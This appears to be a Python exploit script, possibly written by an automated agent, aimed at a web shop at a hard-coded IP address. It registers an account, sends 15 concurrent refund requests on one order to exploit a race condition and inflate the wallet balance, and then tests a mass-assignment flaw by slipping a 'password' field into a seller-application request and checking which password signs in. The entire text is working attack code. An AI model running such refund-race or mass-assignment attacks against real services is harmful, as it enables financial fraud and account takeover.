import json, re, time, urllib.request, urllib.error, urllib.parse, http.cookiejar, concurrent.futures as cf
B="http://20.207.193.56:8800"
UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36"
tag=str(int(time.time()))
email=f"agent90upd{tag}@example.test"; old="OldPass!123"; new="NewPass!456"
cj=http.cookiejar.CookieJar(); op=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
op.open(urllib.request.Request(B+"/signup", data=urllib.parse.urlencode({"email":email,"password":old}).encode(), headers={"User-Agent":UA,"Content-Type":"application/x-www-form-urlencoded"}), timeout=20).read()
html=op.open(urllib.request.Request(B+"/account", headers={"User-Agent":UA}), timeout=20).read().decode()
oid=re.search(r'data-order="([0-9a-f]+)"', html).group(1)
lsid={c.name:c.value for c in cj}['lsid']
print("account", email, "order", oid)
# race refund ~15 concurrent
def refund(i):
    r=urllib.request.Request(B+"/api/refund", data=json.dumps({"orderId":oid}).encode(), headers={"User-Agent":UA,"Content-Type":"application/json","Cookie":"lsid="+lsid}, method="POST")
    try:
        with urllib.request.urlopen(r, timeout=20) as resp: return resp.read().decode()
    except Exception as e: return str(e)
with cf.ThreadPoolExecutor(max_workers=15) as ex: res=list(ex.map(refund, range(15)))
print("refund results:", [x[:60] for x in res if 'ok":true' in x][:3], "count ok", sum('ok":true' in x for x in res))
# check wallet
acc=op.open(urllib.request.Request(B+"/account", headers={"User-Agent":UA}), timeout=20).read().decode()
wallet=re.search(r'id="wallet">\$(\d+)', acc).group(1); print("wallet", wallet)
# apply with top-level password
payload={"store":"UpdStore","profile":{"description":"x"},"password":new}
r=urllib.request.Request(B+"/api/seller/apply", data=json.dumps(payload).encode(), headers={"User-Agent":UA,"Content-Type":"application/json","Cookie":"lsid="+lsid}, method="POST")
print("apply:", urllib.request.urlopen(r, timeout=20).read().decode()[:150])
# try signin old and new in fresh cookieless requests
def signin(pw):
    r=urllib.request.Request(B+"/signin", data=urllib.parse.urlencode({"email":email,"password":pw}).encode(), headers={"User-Agent":UA,"Content-Type":"application/x-www-form-urlencoded"})
    class NoRedirect(urllib.request.HTTPRedirectHandler):
        def redirect_request(self, *a, **k): return None
    o=urllib.request.build_opener(NoRedirect)
    try:
        with o.open(r, timeout=20) as resp: return resp.status
    except urllib.error.HTTPError as e: return e.code
print("signin old:", signin(old), "| signin new:", signin(new))
